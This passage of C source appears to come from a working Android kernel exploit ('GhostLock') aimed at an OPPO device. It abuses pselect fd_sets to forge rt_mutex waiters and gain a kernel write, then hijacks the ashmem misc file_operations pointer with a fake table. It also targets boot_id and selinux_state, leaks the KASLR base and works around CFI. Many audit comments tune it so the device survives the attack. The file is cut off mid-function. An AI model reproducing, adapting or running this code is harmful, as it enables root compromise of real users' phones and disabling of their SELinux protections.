#include "common.h"

/* Default 24 retries is hostile when a single miss panics the device. */
#ifndef PSELECT_CFI_ROUTE_ATTEMPTS
/* a.so live: attempt=1..24 with cfi miss refresh */
#define PSELECT_CFI_ROUTE_ATTEMPTS 24
#endif

atomic_int cfi_stage_done;
uint64_t fops_before;
uint64_t fops_after;
int cfi_attempts;
int pipe_stage_attempts;
int cfi_dirty_seen;
int cfi_last_step;
int cfi_last_errno;
int misc_fops_maybe_fake;
int kaslr_done;
int kaslr_step;
uint64_t kaslr_fops_alias;
uint64_t kaslr_open_ptr;
uint64_t kaslr_ioctl_ptr;
uint64_t kaslr_mmap_ptr;
uint64_t kaslr_release_ptr;
uint64_t kaslr_show_fdinfo_ptr;
uint64_t kaslr_base;
uint64_t kaslr_slide;
/* Raw pointer parsed from boot_id after GhostLock pselect writeback */
uint64_t boot_id_leaked_ptr;
int boot_id_leak_is_kimage;
int boot_id_leak_is_physmap;
int boot_id_leak_is_hybrid;
uint64_t slide_bootid_hi_capture;
uint64_t kaslr_expected_ioctl;
uint64_t kaslr_expected_mmap;
uint64_t kaslr_expected_release;
uint64_t kaslr_expected_show_fdinfo;
uint64_t slide_bootid_before;
uint64_t slide_bootid_after;
ssize_t slide_bootid_restore_ret = -1;

static int route_delay_usec(int attempt) {
  static const int delays[] = {
    0, 10000, 30000, 70000, 100000, 150000, 20000, 120000,
  };

  int count = (int)(sizeof(delays) / sizeof(delays[0]));
  return delays[(attempt - 1) % count];
}

/* Max words in one fd_set (fd_set is FD_SETSIZE bits = 1024 bits = 16 words). */
#define FDSET_MAX_WORDS ((int)(FD_SETSIZE / (8 * sizeof(unsigned long))))

void fdset_put_word(fd_set *set, int word, uint64_t value) {
  /*
   * AUDIT L3 (2026-12-05): bounds check. `word` comes from
   * global_word % words_per_set; with NFDS=320 it is at most 4, but a
   * future NFDS change (or >1024) would write past the on-stack fd_set.
   *
   * AUDIT P-8 (round 25, 2026-12-12): this used to be pr_error() (printf +
   * exit(-1)) followed by a dead `return`. It is unreachable today, but a
   * future NFDS change would turn it into an exit INSIDE the fake-fops
   * window (these helpers are called from do_pselect_fake_lock_route /
   * prepare_pselect_fdsets), abandoning the restore barrier and leaving
   * *ashmem_misc.fops pointing at the sprayed page. Report and skip the
   * store instead: the caller's route simply misses, which is the path
   * that already marks the state dirty.
   */
  if (word < 0 || word >= FDSET_MAX_WORDS) {
    pr_warning("fdset_put_word out of range word=%d (max=%d) — NFDS too "
               "large; skipping store (不 exit)\n",
               word, FDSET_MAX_WORDS - 1);
    return;
  }
  unsigned long *bits = (unsigned long *)set;
  bits[word] = (unsigned long)value;
}

uint64_t fdset_get_word(const fd_set *set, int word) {
  /*
   * AUDIT L3/P-8 (2026-12-12): mirror fdset_put_word()'s bounds check for
   * the read side. `word` is bounded today, but an out-of-range index here
   * would read past the on-stack fd_set (stack disclosure / garbage into
   * the waiter layout). Return 0 for an invalid index rather than reading
   * out of bounds.
   */
  if (word < 0 || word >= FDSET_MAX_WORDS) {
    return 0;
  }
  const unsigned long *bits = (const unsigned long *)set;
  return bits[word];
}

// AUDIT R42 (H): 用位图记录 open_selected_fds 通过 dup2 覆盖的 fd，路由结束时统一关闭。
static uint32_t selected_dup2_bitmap[(PSELECT_ROUTE_NFDS + 31) / 32];

static void close_selected_dup2_fds(int ex0, int ex1, int ex2, int ex3) {
  for (int fd = 0; fd < PSELECT_ROUTE_NFDS; fd++) {
    uint32_t bit = 1u << (fd % 32);
    if (!(selected_dup2_bitmap[fd / 32] & bit)) {
      continue;
    }
    selected_dup2_bitmap[fd / 32] &= ~bit;
    if (fd == ex0 || fd == ex1 || fd == ex2 || fd == ex3) {
      continue;
    }
    close(fd);
  }
}

int open_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd, int write_fd) {
  /*
   * BUGFIX (device audit): MUST bind selected fds to a blocking
   * read-end / timerfd, NOT the pipe write-end. Write-end is always ready
   * → pselect returns immediately → consumer walks after stack is gone →
   * PANIC_ON_OOPS. JoinChang uses read_fd for all selected bits.
   */
  (void)write_fd;
  memset(selected_dup2_bitmap, 0, sizeof(selected_dup2_bitmap)); /* AUDIT R42 */
  /*
   * AUDIT M1 (2026-12-05): the waiter words are kernel pointers whose set
   * bits spill across the fd range (the 0xffffff80.. high half alone sets
   * fds ~38..63, ~103..127, ~167..191). dup2()ing over every set bit will
   * CLOSE whatever lives at those numbers.
   *
   * Two-part fix:
   *   - stdio (0..2) is never touched (losing stderr kills all diagnostics).
   *   - the fds that pin critical kernel state (the reclaim_sv socketpair
   *     whose skb holds the fake page) are relocated above
   *     PSELECT_ROUTE_NFDS by prepare_kernel_page(), so they cannot appear
   *     in the loop; if one ever does we refuse rather than corrupt it.
   *
   * Everything else MUST be dup2'd even if already open: an fd that is open
   * but not readable would make pselect return immediately, which is exactly
   * the panic mode this helper exists to prevent.
   */
  int high_read = fcntl(read_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 32);
  if (high_read < 0) {
    /*
     * AUDIT P-3 (round 4, 2026-12-12): was pr_error() -> exit(-1) inside the
     * fake-fops window. Return 0 so do_pselect_fake_lock_route() can mark the
     * state dirty and bail out to main.c's restore barrier.
     */
    pr_warning("pselect F_DUPFD read errno=%d — returning failure\n", errno);
    fsync(STDERR_FILENO);
    return 0;
  }
  int bound = 0;
  for (int fd = 0; fd < PSELECT_ROUTE_NFDS; fd++) {
    if (!(FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex))) {
      continue;
    }
    if (fd <= STDERR_FILENO) {
      /* A waiter word set a stdio bit; skip rather than destroy stderr.
       * pselect still sees a valid fd there in practice (stdio is open). */
      continue;
    }
    if (fd == high_read || fd == read_fd || fd == write_fd) {
      continue;
    }
    if (dup2(high_read, fd) < 0) {
      /*
       * AUDIT P-3 (round 4): was pr_error() -> exit(-1) in the MIDDLE of the
       * dup2 loop with hundreds of fds already rewritten. Returning 0 lets the
       * caller bail out cleanly; the leaked high_read is closed below.
       */
      pr_warning("pselect dup2 fd=%d errno=%d — aborting fd bind\n", fd,
                 errno);
      fsync(STDERR_FILENO);
      /* high_read 由调用方统一关闭，避免重复 close；回收已覆盖的目标 fd。 */
      close_selected_dup2_fds(high_read, read_fd, -1, -1);
      return 0;
    }
    selected_dup2_bitmap[fd / 32] |= (1u << (fd % 32)); /* AUDIT R42 (H) */
    bound++;
  }
  close(high_read);
  if (dup2(read_fd, PSELECT_ROUTE_NFDS - 1) < 0) {
    /* AUDIT P-3 (round 4): was pr_error() -> exit(-1). */
    pr_warning("pselect dup2 reserved fd errno=%d — returning failure\n",
               errno);
    fsync(STDERR_FILENO);
    close_selected_dup2_fds(read_fd, -1, -1, -1); /* AUDIT R42 (H) */
    return 0;
  }
  selected_dup2_bitmap[(PSELECT_ROUTE_NFDS - 1) / 32] |=
      (1u << ((PSELECT_ROUTE_NFDS - 1) % 32)); /* AUDIT R42 (H) */
  FD_SET(PSELECT_ROUTE_NFDS - 1, ex);
  pr_info("pselect fd bind: bound %d set bits (block on read_fd)\n", bound);
  return 1;
}


/* Place waiter qword at global word index across in/out/ex (JoinChang). */
static int pselect_words_per_set(void) {
  int bits_per_word = (int)(8 * sizeof(unsigned long));
  return (PSELECT_ROUTE_NFDS + bits_per_word - 1) / bits_per_word;
}

static void pselect_put_global_word(fd_set *in, fd_set *out, fd_set *ex,
                                    int words_per_set, int global_word,
                                    uint64_t value) {
  if (global_word < 0 || words_per_set <= 0) {
    return;
  }
  int set_idx = global_word / words_per_set;
  int word_idx = global_word % words_per_set;
  switch (set_idx) {
    case 0:
      fdset_put_word(in, word_idx, value);
      break;
    case 1:
      fdset_put_word(out, word_idx, value);
      break;
    case 2:
      fdset_put_word(ex, word_idx, value);
      break;
    default:
      /*
       * AUDIT L2 (2026-12-05): silently dropping a waiter word breaks the
       * rt_mutex_waiter layout and makes the kernel read garbage for
       * wake_state/ww_ctx → wake path panic. This is a configuration
       * error, not a runtime condition: report it loudly.
       *
       * AUDIT P-8 (round 25, 2026-12-12): it used to "fail fast" with
       * pr_error() = printf + exit(-1), which is an exit inside the
       * fake-fops window (this runs from prepare_pselect_fdsets →
       * do_pselect_fake_lock_route): the process would die before
       * try_cfi_stage()'s fail: restore or main.c's restore barrier could
       * put the real table back → dangling fops → PANIC_ON_OOPS. Warn and
       * fall through; the resulting route miss is recorded as dirty by the
       * caller.
       */
      pr_warning("pselect cannot place waiter word %d/%d (NFDS too small: "
                 "words_per_set=%d, only 3 sets available) — route will miss "
                 "(不 exit)\n",
                 global_word, words_per_set * 3, words_per_set);
      break;
  }
}

void prepare_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex) {
  FD_ZERO(in);
  FD_ZERO(out);
  FD_ZERO(ex);

  /*
   * words_per_set=5 (NFDS=320): tree=in[0..4], pi=out[0..4],
   * task=ex[0], lock=ex[1], wake=ex[2]. PKJ110 stages-ok proved this map.
   *
   * JoinChang parent-store (NOT Nebula lock=target-8):
   *   rb_node: parent@0, right@8, left@16
   *   __rb_change_child: if (parent->left==node) write left; else write right
   *   parent = target-8 → right at *target, left at target+8
   *   *selinux_state==1 ≠ stack node → left!=node → WRITE *target = child
   *   lock = page fake_lock only — Nebula lock=target-8 overlays owner on
   *   selinux status page at +16 → wake_up_state panic (root-run-8/18).
   *
   * Classic FOPS: in[0]=fake_w0, lock=fake_lock.
   */
  if (pselect_custom_write_enabled()) {
    /*
     * Device fact: SIMPLE in0=fake_w0 never overwrites boot_id (proven
     * in earlier diagnostics). Proven write path is classic slide stack
     * layout: full waiter on pselect fdset words (not a pointer to
     * sprayed page waiter).
     *
     * Left-write (mode=1): *left = parent|color
     *   parent = page_base (4K-aligned → low byte 0 if color RED)
     *   left   = pselect_custom_target (misc.fops / boot_id)
     * Do NOT put target-8 on stack as lock (reboots via notif_lock).
     */
    int words_per_set = pselect_words_per_set();
    /*
     * left-write *target = tree_pc|color.
     * store_value=0 means "use page_base" (FOPS_PI_ONLY default). A
     * non-zero pselect_custom_value is an explicit parent (fake_fops for
     * the live *ashmem_misc.fops hijack).
     */
    uint64_t tree_pc = pselect_custom_value ? (uint64_t)pselect_custom_value
                                            : (uint64_t)page_base;
    uint64_t tree_right = 0;
    uint64_t tree_left = (uint64_t)pselect_custom_target;
    struct {
      int word;
      uint64_t value;
    } words[] = {
      {0, tree_pc},
      {1, tree_right},
      {2, tree_left},
      {3, FAKE_WAITER_PRIO},
      {4, 0},
      {5, tree_pc},
      {6, tree_right},
      {7, tree_left},
      {8, FAKE_WAITER_PRIO},
      {9, 0},
      /* a.so uses init_task (real task_struct) here, NOT a sprayed page:
       * pselect return path derefs waiter->task; fake_task (heap page)
       * panics ~50% on PKJ110. text_addr(INIT_TASK) matches a.so
       * do_pselect_fake_lock_route: ex[0] = text_addr(profile->0xe8). */
      {10, (uint64_t)text_addr(INIT_TASK)},
      {11, (uint64_t)fake_lock},
      {12, 3},
      {13, 0},
    };
    for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
      pselect_put_global_word(in, out, ex, words_per_set, words[i].word,
                              words[i].value);
    }
    pr_info("pselect custom stack mode=%d tree_pc=%016llx left=%016llx "
            "right=%016llx lock=%016zx task=%016zx\n",
            pselect_custom_write, (unsigned long long)tree_pc,
            (unsigned long long)tree_left, (unsigned long long)tree_right,
            fake_lock, fake_task);
    return;
  }

  /* Unreachable in the current chain: every do_pselect entry arms the
   * custom write first (classic in0=fake_w0 stack never overwrote
   * boot_id on this device — kept only as a compile-checked fallback). */
  fdset_put_word(in, 0, (uint64_t)fake_w0);
  fdset_put_word(in, 1, 0);
  fdset_put_word(in, 2, 0);
  fdset_put_word(in, 3, 0);
  /* a.so: ex[0]=init_task (real task), ex[1]=fake_lock. */
  fdset_put_word(ex, 0, (uint64_t)text_addr(INIT_TASK));
  fdset_put_word(ex, 1, (uint64_t)fake_lock);
  fdset_put_word(ex, 2, 3);
  fdset_put_word(ex, 3, 0);
}

void do_pselect_fake_lock_route(void) {
  // AUDIT R42 (D): abort 已置位时直接退出，不进入破坏性路由。
  if (atomic_load(&route_abort_flag)) {
    return;
  }
  if (!page_base || !fake_lock || !fake_fops) {
    cfi_last_step = 30;
    cfi_last_errno = 0;
    /*
     * AUDIT P-6 (round 4, 2026-12-12): pr_error() here exits a WAITER THREAD's
     * process. exit() is not thread-local — it tears down the whole exploit,
     * including the main thread sitting in restore_real_fops_or_park(), and
     * any fake work already linked into system_unbound_wq. This particular
     * site is the benign one (page_base is NULL, so no destructive store was
     * ever armed), but it must not exit regardless: report and return.
     */
    pr_warning("pselect route missing kernel page base=%016zx lock=%016zx "
               "fops=%016zx — aborting route（不 exit）\n",
               page_base, fake_lock, fake_fops);
    fsync(STDERR_FILENO);
    return;
  }

  int calls = 0;
  int success = 0;
  int route_verified = 0;
  int custom = pselect_custom_write_enabled();
  // AUDIT R42 (F2): custom 路由 max_attempts 固定为 1，不开放环境变量放大。
  int max_attempts = custom ? 1 : PSELECT_CFI_ROUTE_ATTEMPTS;
  if (!custom) {
    /*
     * AUDIT R42 (F2/H): 非 custom 路径读取次数时校验 endptr/errno。
     */
    char *ma = getenv("GHOSTLOCK_FOPS_MAX_ATTEMPTS");
    if (ma && ma[0]) {
      char *endp = NULL;
      errno = 0;
      unsigned long v = strtoul(ma, &endp, 0);
      if (errno == 0 && endp != ma && *endp == '\0' && v >= 1) {
        max_attempts = v > 24 ? 24 : (int)v;
      }
    }
  }
  int skip_cfi = 0;
  {
    char *sc = getenv("GHOSTLOCK_FOPS_SKIP_CFI");
    skip_cfi = sc && sc[0] == '1';
    if (skip_cfi) {
      pr_info("FOPS_SKIP_CFI=1: PI route only (no try_cfi_stage / no ashmem call)\n");
    }
  }

  for (int route_attempt = 1; route_attempt <= max_attempts; route_attempt++) {
    if (atomic_load(&route_abort_flag)) { /* AUDIT R42 (D) */
      pr_warning("pselect route abort requested before attempt=%d\n",
                 route_attempt);
      break;
    }
    if (route_attempt != 1) {
      page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);
      if (!page_base || !fake_lock || !fake_fops) {
        cfi_last_step = 34;
        cfi_last_errno = errno;
        /*
         * AUDIT P-6 (round 4): on a retry the PREVIOUS iteration may already
         * have performed the destructive store (route_signal==0 does not prove
         * the kernel-side store did not land — see the comment at the miss
         * handler below). Exiting here would abandon that state. Mark dirty and
         * let main.c's restore barrier handle it.
         */
        pr_warning("pselect retry page prepare failed attempt=%d base=%016zx "
                   "lock=%016zx fops=%016zx — marking dirty, caller restores\n",
                   route_attempt, page_base, fake_lock, fake_fops);
        fsync(STDERR_FILENO);
        misc_fops_maybe_fake = 1;
        cfi_dirty_seen = 1;
        break;
      }
    }
    /*
     * AUDIT C-1 (2026-12-05): re-arm the custom write mode AFTER the page
     * has been (re)prepared. prepare_good_kernel_page() updates the global
     * fake_fops (util.c:583) and frees the previous page via
     * close_reclaim_sockets(), so arming before the re-prepare (the old
     * code did it at the bottom of the loop, before `continue`) left
     * pselect_custom_value pointing at a page that no longer exists →
     * *ashmem_misc.fops became a dangling pointer → next ashmem open
     * walked a freed table and panicked.
     */
    if (custom) {
      set_pselect_write_mode(data_addr(ASHMEM_MISC_FOPS), fake_fops, 1);
    }

    int pipefd[2];
    /*
     * AUDIT P-6 (round 4, 2026-12-12): was SYSCHK(pipe(pipefd)) — an implicit
     * pr_error() -> exit inside the dirty window, invisible to a grep for
     * pr_error. On a retry iteration the previous store may have landed, so
     * mark dirty and break rather than die.
     */
    if (pipe(pipefd) != 0) {
      cfi_last_step = 35;
      cfi_last_errno = errno;
      pr_warning("pselect pipe() failed errno=%d attempt=%d — marking dirty, "
                 "caller restores\n", errno, route_attempt);
      fsync(STDERR_FILENO);
      if (!custom) {
        /* Non-custom path never armed the destructive store. */
        misc_fops_maybe_fake = 0;
      } else if (route_attempt > 1) {
        misc_fops_maybe_fake = 1;
        cfi_dirty_seen = 1;
      }
      break;
    }
    /*
     * JoinChang: timerfd for custom-write (never-ready, blocks select);
     * pipe read-end for classic FOPS path.
     */
    int block_fd = pipefd[0];
    int own_block = 0;
    if (custom) {
      int tfd = (int)syscall(SYS_timerfd_create, CLOCK_MONOTONIC, 0);
      if (tfd >= 0) {
        block_fd = tfd;
        own_block = 1;
      } else {
        pr_warning("timerfd_create errno=%d; using pipe read\n", errno);
      }
    }
    int high_read = fcntl(block_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 16);
    if (high_read < 0) {
      /*
       * AUDIT M3 (2026-12-05): this used to be a pr_warning + return from
       * the void helper, so the caller still ran pselect with a fd_set full
       * of set bits for fds that do not exist → instant EBADF → scored as a
       * normal "route miss" and burned the whole retry ladder. Fail the
       * attempt loudly instead.
       *
       * AUDIT P-6 (round 4): "loudly" must not mean exit(-1) — we are inside
       * the dirty window and the waiter thread's exit() would kill the whole
       * process, including main.c's restore barrier.
       */
      cfi_last_step = 31;
      cfi_last_errno = errno;
      pr_warning("pselect F_DUPFD read errno=%d attempt=%d — failing this "
                 "attempt\n", errno, route_attempt);
      fsync(STDERR_FILENO);
      if (own_block) {
        close(block_fd);
      }
      close(pipefd[0]);
      close(pipefd[1]);
      if (custom && route_attempt > 1) {
        misc_fops_maybe_fake = 1;
        cfi_dirty_seen = 1;
      }
      break;
    }

    fd_set in;
    fd_set out;
    fd_set ex;
    prepare_pselect_fdsets(&in, &out, &ex);
    if (!open_selected_fds(&in, &out, &ex, high_read, pipefd[1])) {
      cfi_last_step = 31;
      cfi_last_errno = errno;
      /*
       * AUDIT P-3/P-6 (round 4, 2026-12-12): was pr_error() -> exit(-1).
       * Before this round this branch did not even exist in the binary: the
       * callee's own pr_error()s made "open_selected_fds never returns 0"
       * provable, and clang deleted the whole check. Now that the callee
       * returns 0 honestly, this handler is live again — and it must not exit.
       */
      pr_warning("pselect fd set bind failed errno=%d attempt=%d — failing "
                 "this attempt\n", errno, route_attempt);
      fsync(STDERR_FILENO);
      close(high_read);
      if (own_block) {
        close(block_fd);
      }
      close(pipefd[0]);
      close(pipefd[1]);
      close_selected_dup2_fds(-1, -1, -1, -1); /* AUDIT R42 (H) */
      if (custom && route_attempt > 1) {
        misc_fops_maybe_fake = 1;
        cfi_dirty_seen = 1;
      }
      break;
    }
    pr_info("pselect route setup custom=%d page=%016zx page_lock=%016zx "
            "stack_lock=%016zx w0=%016zx task=%016zx parent=%016zx right=%016zx "
            "kaslr_done=%d kaslr_base=%016zx\n",
            custom, page_base, fake_lock,
            fake_lock, fake_w0, fake_task, fake_parent,
            fake_right, kaslr_done, kaslr_base);
    if (!custom) {
      pr_info("pselect FOPS text handlers read_iter=%016zx write_iter=%016zx "
              "open=%016zx\n",
              text_addr(CONFIGFS_READ_ITER), text_addr(CONFIGFS_BIN_WRITE_ITER),
              text_addr(ASHMEM_OPEN));
    }
    if (custom) {
      pr_info("pselect custom mode=%d in0=%s target=%016zx lock=%016zx "
              "right=%016zx\n",
              pselect_custom_write,
              pselect_custom_write == 1 ? "tree_fields" : "fake_w0",
              pselect_custom_target, fake_lock, fake_right);
    }
    fsync(STDERR_FILENO);

    atomic_store(&consumer_calls, 0);
    atomic_store(&consumer_success, 0);
    atomic_store(&punch_consume_stop, 0);
    /*
     * Timing (facts):
     * - root-run-6: custom delay=0 + PI success=1, ALIVE (enforce still 1).
     * - root-run-25: custom delay=50000 → REBOOT during pselect (worse).
     * - a.so main FOPS path uses 50ms; a.so SELinux is pipe_phys direct
     *   write after physrw, NOT JoinChang constrained write (string:
     *   "root selinux direct write ok=%d").
     * Keep custom delay=0 for survival (live: delay=50000 + custom reboots
      * during pselect ENTER). Env PSELECT_ROUTE_DELAY_USEC applies only to
      * non-custom routes; custom ignores it unless GHOSTLOCK_CUSTOM_DELAY=1.
      */
    int delay_usec = custom ? 0 : route_delay_usec(route_attempt);
    {
      char *envd = getenv("PSELECT_ROUTE_DELAY_USEC");
      char *force_custom = getenv("GHOSTLOCK_CUSTOM_DELAY");
      int allow_env = !custom || (force_custom && force_custom[0] == '1');
      if (allow_env && envd && envd[0]) {
        /* AUDIT R42 (H): endptr/errno 校验并把延迟限幅到 0..100000 us。 */
        char *endp = NULL;
        errno = 0;
        unsigned long dv = strtoul(envd, &endp, 0);
        if (errno == 0 && endp != envd && *endp == '\0' && envd[0] != '-') {
          if (dv > 100000UL) {
            dv = 100000UL;
          }
          delay_usec = (int)dv;
        }
      }
    }
    atomic_store(&main_route_delay_usec, delay_usec);
    pr_info("pselect ENTER attempt=%d delay_usec=%d skip_cfi=%d custom=%d\n",
            route_attempt, delay_usec, skip_cfi, custom);
    fsync(STDERR_FILENO);
    atomic_store(&punch_consume_go, route_attempt);

    errno = 0;
    int ret;
    int saved_errno;
    {
      struct timespec timeout = {
          .tv_sec = PSELECT_TIMEOUT_SEC,
          .tv_nsec = 0,
      };
      ret = pselect(PSELECT_ROUTE_NFDS, &in, &out, &ex, &timeout, NULL);
      saved_errno = errno;
    }
    atomic_store(&punch_consume_go, 0);
    /*
     * AUDIT R42 (F3): punch_consume_active 现为单一原子 in_flight 计数，
     * 等待其归零（in_flight==0）后再读 consumer_calls/consumer_success。
     * AUDIT C-3 (2026-12-05): wait for the consumer to actually finish its
     * sched_setattr() before reading the counters or touching the page.
     * consumer_calls is bumped BEFORE the syscall and consumer_success
     * AFTER it returns (main.c:105/118), so without this wait there is a
     * window where the write has already landed but success is still 0 →
     * routed as a miss → the retry re-sprays and frees the page while the
     * consumer is still walking fake_task/fake_lock inside it → panic.
     */
    for (int w = 0; w < 2000; w++) {
      if (!atomic_load(&punch_consume_active)) {
        break;
      }
      usleep(1000);
    }
    if (atomic_load(&punch_consume_active)) {
      /*
       * AUDIT A-5 (round 25, 2026-12-12): a consumer still inside
       * sched_setattr() after 2s is exactly the case where the destructive
       * PI-walk store most plausibly DID land — the syscall is slow because
       * it is walking our fake rt_mutex_waiter. This `break` happens BEFORE
       * the counter reads below, so calls/success keep the zeros stored
       * above, route_signal stays 0, route_verified stays 0, and the run
       * would continue with misc_fops_maybe_fake == 0 → main.c's
       * restore_real_fops_or_park() returns immediately and the process
       * dies while a kernel thread is still walking the sprayed page
       * (PANIC_ON_OOPS). Record "dirty, unverified" BEFORE breaking so the
       * caller's restore/park barrier always runs.
       */
      misc_fops_maybe_fake = 1;
      cfi_dirty_seen = 1;
      cfi_last_step = 37;
      pr_warning("pselect consumer still active after 2s wait; not "
                 "re-preparing page — marking dirty, caller restores\n");
      fsync(STDERR_FILENO);
      break;
    }
    calls = atomic_load(&consumer_calls);
    success = atomic_load(&consumer_success);
    pr_info("pselect RETURN attempt=%d ret=%d errno=%d calls=%d success=%d "
            "delay=%d custom=%d\n",
            route_attempt, ret, saved_errno, calls, success, delay_usec, custom);
    fsync(STDERR_FILENO);

    int route_signal = calls > 0 && success > 0;
    if (route_signal) {
      /* Custom data write: PI walk is the payload; no FOPS/configfs. */
      if (pselect_custom_write_enabled()) {
        cfi_last_step = 0;
        cfi_last_errno = 0;
        route_verified = 1;
        pr_info("pselect custom-write route ok attempt=%d calls=%d success=%d\n",
                   route_attempt, calls, success);
      } else if (skip_cfi) {
        cfi_last_step = 0;
        cfi_last_errno = 0;
        route_verified = 1;
        pr_info("pselect FOPS PI route ok (SKIP_CFI) attempt=%d calls=%d "
                   "success=%d — hijack window survived; CFI not attempted\n",
                   route_attempt, calls, success);
      } else if (try_cfi_stage()) {
        cfi_last_step = 0;
        route_verified = 1;
      } else if (!cfi_last_step) {
        cfi_last_step = 32;
      }
    } else if (!route_verified) {
      cfi_last_step = 33;
      cfi_last_errno = saved_errno;
    }

    close(high_read);
    if (own_block) {
      close(block_fd);
    }
    close(pipefd[0]);
    close(pipefd[1]);
    close_selected_dup2_fds(high_read, block_fd, pipefd[0], pipefd[1]); /* R42 */

    if (route_verified || cfi_dirty_seen) {
      close_selected_dup2_fds(-1, -1, -1, -1); /* AUDIT R42 (H) */
      break;
    }
    /*
     * route_signal == 0 (pselect returned without consumer write — run75
     * style miss): refresh the FOPS payload page and retry instead of
     * giving up.
     *
     * AUDIT C-1 (2026-12-05): the re-arm now happens at the TOP of the next
     * iteration, after prepare_good_kernel_page() has produced the new
     * fake_fops. Arming here (against the old, about-to-be-freed page) was
     * the bug.
     */
    if (!route_signal) {
      /*
       * AUDIT C-1/C-3 (2026-12-05): a miss may still have installed the
       * fake fops — the store is performed by the kernel inside the PI walk,
       * and sched_setattr can return non-zero after doing it. We cannot
       * restore from here (this routine has no arb-write fd), so refuse to
       * respray: replacing/freeing the page now would leave *misc.fops
       * dangling and the next open("/dev/ashmem") would walk a freed table.
       * main.c restores the real table (misc_fops_maybe_fake) before it
       * exits, and try_cfi_stage() verifies it.
       */
      if (custom) {
        /*
         * AUDIT C-1 (round 2, 2026-12-05): this used to be
         *   pr_error("...NOT respraying..."); fsync(); misc_fops_maybe_fake = 1;
         * pr_error() is `printf + exit(-1)`, so the flag assignment, the dirty
         * marker and the break were ALL dead code: the process exited with
         * *ashmem_misc.fops possibly still pointing at the sprayed page, which
         * is the exact dangling-fops panic C-1 was raised to prevent.
         *
         * Correct order: RECORD the state first, then return to the caller so
         * it can restore the real table with its arb-write fd (main.c). Only
         * after that restore fails do we park (main.c's helper does that).
         */
        misc_fops_maybe_fake = 1;
        cfi_dirty_seen = 1;
        cfi_last_step = 36;
        pr_warning("pselect miss on the destructive custom path attempt=%d/%d "
                   "ret=%d errno=%d calls=%d success=%d — NOT respraying; "
                   "caller must restore *ashmem_misc.fops\n",
                   route_attempt, max_attempts, ret, saved_errno, calls, success);
        fsync(STDERR_FILENO);
        break;
      }
      pr_info("pselect route miss attempt=%d/%d ret=%d errno=%d calls=%d "
              "success=%d; refreshing FOPS page\n",
              route_attempt, max_attempts, ret, saved_errno, calls, success);
      fsync(STDERR_FILENO);
      continue;
    }
    pr_info("pselect cfi miss attempt=%d/%d step=%d errno=%d; refreshing FOPS page\n",
            route_attempt, PSELECT_CFI_ROUTE_ATTEMPTS, cfi_last_step,
            cfi_last_errno);
  }
  close_selected_dup2_fds(-1, -1, -1, -1); /* AUDIT R42 (H): 路由结束兜底关闭 */
  pr_info("pselect route done calls=%d success=%d step=%d errno=%d\n",
          calls, success, cfi_last_step, cfi_last_errno);
}

int repair_fake_fops_llseek(int fd) {
  uint64_t llseek = text_addr(NOOP_LLSEEK);
  uint64_t after = 0;
  uintptr_t slot = fake_fops + FOPS_LLSEEK_OFF;
  ssize_t wr = configfs_write_once(fd, slot, &llseek, sizeof(llseek));
  ssize_t rd = configfs_read_once(fd, slot, &after, sizeof(after));
  return wr == (ssize_t)sizeof(llseek) &&
         rd == (ssize_t)sizeof(after) &&
         after == llseek;
}

/*
 * Offset of show_fdinfo inside the REAL ashmem_fops table, as resolved by
 * leak_kernel_base(). OPPO's table has it at 0xd8 (target.h); some trees use
 * 0xd0. refresh_fake_fops_text() must fill the same slot the real table uses,
 * otherwise the fake table has a NULL slot where the kernel will call through
 * (AUDIT L1, 2026-12-05).
 */
static size_t fops_show_fdinfo_off = FOPS_SHOW_FDINFO_OFF;

int refresh_fake_fops_text(int fd) {
  struct fops_slot {
    size_t off;
    uint64_t value;
  } slots[] = {
    {FOPS_READ_ITER_OFF, text_addr(CONFIGFS_READ_ITER)},
    {FOPS_WRITE_ITER_OFF, text_addr(CONFIGFS_BIN_WRITE_ITER)},
    {FOPS_IOCTL_OFF, text_addr(ASHMEM_IOCTL)},
    {FOPS_COMPAT_IOCTL_OFF, text_addr(ASHMEM_COMPAT_IOCTL)},
    {FOPS_MMAP_OFF, text_addr(ASHMEM_MMAP)},
    {FOPS_OPEN_OFF, text_addr(ASHMEM_OPEN)},
    {FOPS_RELEASE_OFF, text_addr(ASHMEM_RELEASE)},
    {FOPS_SPLICE_READ_OFF, text_addr(COPY_SPLICE_READ)},
  };

  for (size_t i = 0; i < sizeof(slots) / sizeof(slots[0]); i++) {
    uintptr_t target = fake_fops + slots[i].off;
    if (kernel_write_data(fd, target, &slots[i].value,
        sizeof(slots[i].value)) !=
        (ssize_t)sizeof(slots[i].value)) {
      return 0;
    }
  }
  /* Fill show_fdinfo at whichever offset the real table actually uses. */
  {
    uint64_t show = text_addr(ASHMEM_SHOW_FDINFO);
    uintptr_t target = fake_fops + fops_show_fdinfo_off;
    if (kernel_write_data(fd, target, &show, sizeof(show)) !=
        (ssize_t)sizeof(show)) {
      return 0;
    }
  }
  return 1;
}

int leak_kernel_base(int fd) {
  kaslr_fops_alias = p0_data_alias(ASHMEM_FOPS);
  kaslr_open_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_OPEN_OFF);
  kaslr_ioctl_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_IOCTL_OFF);
  kaslr_mmap_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_MMAP_OFF);
  kaslr_release_ptr = kernel_read64(fd, kaslr_fops_alias + FOPS_RELEASE_OFF);
  kaslr_show_fdinfo_ptr =
    kernel_read64(fd, kaslr_fops_alias + FOPS_SHOW_FDINFO_OFF);
  /*
   * AUDIT L1 (2026-12-05): FOPS_SHOW_FDINFO_OFF is 0xd8 (target.h). The old
   * "alt" probe re-read 0xd8 — the exact same address — so it could never
   * find the 0xd0 layout the comment describes. Probe 0xd0 instead and log
   * which offset actually resolved.
   */
  int show_off_used = FOPS_SHOW_FDINFO_OFF;
  if (!kaslr_show_fdinfo_ptr) {
    uint64_t alt = kernel_read64(fd, kaslr_fops_alias + 0xd0);
    if (is_kernel_ptr(alt)) {
      pr_info("leak_kb show@0x%x=0; using show@0xd0=%016llx\n",
              FOPS_SHOW_FDINFO_OFF, (unsigned long long)alt);
      kaslr_show_fdinfo_ptr = alt;
      show_off_used = 0xd0;
    }
  }
  /*
